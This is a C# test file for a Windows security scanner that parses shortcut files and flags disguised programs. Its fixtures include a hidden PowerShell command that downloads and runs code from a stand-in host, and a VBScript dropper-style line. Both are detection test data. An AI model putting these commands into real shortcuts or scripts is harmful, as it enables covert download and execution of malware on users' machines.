using System.IO;
using System.Linq;
using System.Text;
using KovertShield.Core.Scanning;
using KovertShield.Core.Security;
using Xunit;

namespace KovertShield.Tests;

/// <summary>Full scans check every file in user folders, read shortcuts, and weigh a program's extension by where it is.</summary>
public class ScanDepthTests
{
    /// <summary>A minimal MS-SHLLINK file: header, relative path and arguments as Unicode strings, terminal block, then <paramref name="tail"/>.</summary>
    private static byte[] Lnk(string target, string args, byte[]? tail = null, string? icon = null)
    {
        const uint hasRelativePath = 0x8, hasArguments = 0x20, hasIcon = 0x40, isUnicode = 0x80;
        var ms = new MemoryStream();
        var w = new BinaryWriter(ms);
        w.Write(0x4Cu);
        w.Write(new byte[] { 0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46 });
        w.Write(hasRelativePath | hasArguments | isUnicode | (icon is null ? 0 : hasIcon));
        w.Write(new byte[0x4C - 0x18]);
        void Str(string s) { w.Write((ushort)s.Length); w.Write(Encoding.Unicode.GetBytes(s)); }
        Str(target);
        Str(args);
        if (icon is not null) Str(icon);
        w.Write(0u); // terminal block
        if (tail is not null) w.Write(tail);
        return ms.ToArray();
    }

    [Fact]
    public void Shortcut_reader_finds_what_it_runs()
    {
        var info = ShortcutFile.Parse(Lnk(@"..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "-w hidden -c iex (iwr http://x/a)"));
        Assert.NotNull(info);
        Assert.Equal("powershell.exe", info!.Program);
        Assert.Equal("-w hidden -c iex (iwr http://x/a)", info.Arguments);
        Assert.Equal(0, info.HiddenBytes);
        Assert.NotEmpty(CommandLine.Suspicious(info.CommandLine));
    }

    [Fact]
    public void Shortcut_reader_measures_data_hidden_after_the_shortcut()
    {
        var info = ShortcutFile.Parse(Lnk(@"C:\Windows\System32\cmd.exe", "/c start x.pdf", new byte[100 * 1024]));
        Assert.Equal(100 * 1024, info!.HiddenBytes);
    }

    [Fact]
    public void Shortcut_reader_reads_the_icon_and_rejects_other_files()
    {
        var info = ShortcutFile.Parse(Lnk(@"C:\Windows\System32\cmd.exe", "/c x", icon: @"C:\Users\a\invoice.pdf"));
        Assert.Equal(@"C:\Users\a\invoice.pdf", info!.IconLocation);
        Assert.Null(ShortcutFile.Parse(Encoding.ASCII.GetBytes("MZ this is not a shortcut, it is just some text padded out....... long enough for a header")));
        Assert.Null(ShortcutFile.Parse(new byte[10]));
    }

    [Fact]
    public void Ordinary_shortcut_has_nothing_suspicious()
    {
        var info = ShortcutFile.Parse(Lnk(@"C:\Program Files\Mozilla Firefox\firefox.exe", ""));
        Assert.Equal("firefox.exe", info!.Program);
        Assert.Empty(CommandLine.Suspicious(info.CommandLine));
        Assert.DoesNotContain(info.Program!, ShortcutFile.Interpreters);
    }

    [Fact]
    public void Blank_padding_is_measured()
    {
        Assert.Equal(0, ShortcutFile.LongestBlankRun("abc"));
        Assert.Equal(80, ShortcutFile.LongestBlankRun("/c" + new string(' ', 80) + "x"));
    }

    [Fact]
    public void Truncated_shortcut_does_not_throw()
    {
        var full = Lnk(@"C:\Windows\System32\cmd.exe", "/c " + new string('a', 500));
        for (int n = 0; n < full.Length; n += 7) _ = ShortcutFile.Parse(full.AsSpan(0, n));
    }

    [Theory]
    [InlineData(@"C:\Users\a\AppData\Local\App\core.pyd", false)]
    [InlineData(@"C:\Users\a\AppData\Roaming\discord\modules\discord_voice\discord_voice.node", false)]
    [InlineData(@"C:\Users\a\Downloads\setup.exe.crdownload", false)]
    [InlineData(@"C:\Users\a\AppData\Local\FiveM\plugins\mod.asi", false)]
    [InlineData(@"C:\Users\a\AppData\Local\App\app.exe.old", true)]
    public void Plugins_and_partial_downloads_only_get_a_hash_check(string path, bool deep)
    {
        var (weight, reason, isDeep) = FileAnalyzer.HiddenProgram(Path.GetExtension(path), path);
        Assert.Equal(deep, isDeep);
        Assert.Equal(0, weight);
        Assert.Null(reason);
    }

    [Fact]
    public void A_program_named_like_a_document_or_numbered_exe_scores_as_disguised()
    {
        Assert.Equal(W.Disguised, FileAnalyzer.HiddenProgram(".pdf", @"C:\Users\a\AppData\Local\x\invoice.pdf").Weight);
        Assert.Equal(W.Disguised, FileAnalyzer.HiddenProgram(".exe1", @"C:\Users\a\AppData\Local\x\run.exe1").Weight);
        Assert.Equal(8, FileAnalyzer.HiddenProgram("", @"C:\Users\a\AppData\Local\x\blob").Weight);
    }

    [Fact]
    public void Unusual_extension_counts_more_where_people_open_files()
    {
        var loose = Path.Combine(KnownLocations.Downloads, "song.mp3x");
        Assert.Equal(W.Disguised, FileAnalyzer.HiddenProgram(".mp3x", loose).Weight);
        Assert.Equal(20, FileAnalyzer.HiddenProgram(".cfg", @"C:\Users\nobody-here\AppData\Local\App\data.cfg").Weight);
    }

    [Fact]
    public void Full_scans_take_every_file_in_user_folders_and_shortcuts_always()
    {
        const string cfg = @"C:\Users\a\AppData\Local\App\data.cfg";
        Assert.False(FileAnalyzer.IsCandidate(cfg, userWritable: true));
        Assert.True(FileAnalyzer.IsCandidate(cfg, userWritable: true, everyFile: true));
        Assert.False(FileAnalyzer.IsCandidate(@"C:\Program Files\App\data.cfg", userWritable: false, everyFile: true));
        Assert.True(FileAnalyzer.IsCandidate(@"C:\Users\a\Desktop\Invoice.pdf.lnk", userWritable: true));
        Assert.False(FileAnalyzer.IsCandidate(@"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\App.lnk", userWritable: false));
    }
}

/// <summary>General speed tweaks added alongside the deeper scans.</summary>
public class BackgroundAppTweakTests
{
    [Fact]
    public void Tweak_ids_are_unique()
    {
        var ids = KovertShield.Core.Tuning.Tweaks.TweakCatalog.CreateAll().Select(t => t.Id).ToList();
        Assert.Equal(ids.Count, ids.Distinct().Count());
    }

    [Theory]
    [InlineData("edge-background-off", true)]
    [InlineData("chrome-background-off", true)]
    [InlineData("widgets-off", true)]
    [InlineData("gamebar-tips-off", false)]
    [InlineData("menu-delay-short", false)]
    [InlineData("transparency-off", false)]
    public void Machine_wide_tweaks_go_through_the_service(string id, bool systemWide)
    {
        var t = KovertShield.Core.Tuning.Tweaks.TweakCatalog.CreateAll().Single(x => x.Id == id);
        Assert.Equal(systemWide, t.SystemWide);
        Assert.False(string.IsNullOrWhiteSpace(t.Description));
    }
}

public class LegacyCodePageScriptTests
{
    [Fact]
    public void A_script_in_an_old_code_page_is_still_read_as_a_script()
    {
        // VBScript droppers padded with Windows-1252 junk characters: undecodable as UTF-8, but not binary.
        var junk = new string('\u00C9', 30) + new string('\u00D3', 30);
        var script = "Dim s : s = \"" + junk + "\"\r\nCreateObject(\"WScript.Shell\").Run Chr(112) & Chr(111), 0\r\n";
        var bytes = System.Text.Encoding.Latin1.GetBytes(string.Concat(Enumerable.Repeat(script, 20)));
        var text = System.Text.Encoding.UTF8.GetString(bytes);
        Assert.Contains('\uFFFD', text);
        Assert.False(KovertShield.Core.Scanning.FileAnalyzer.LooksBinary(text));
    }

    [Fact]
    public void Random_bytes_are_still_binary()
    {
        var rnd = new Random(3);
        var bytes = new byte[30000];
        rnd.NextBytes(bytes);
        Assert.True(KovertShield.Core.Scanning.FileAnalyzer.LooksBinary(System.Text.Encoding.UTF8.GetString(bytes)));
        Assert.True(KovertShield.Core.Scanning.FileAnalyzer.LooksBinary(System.Text.Encoding.Latin1.GetString(bytes)));
    }
}
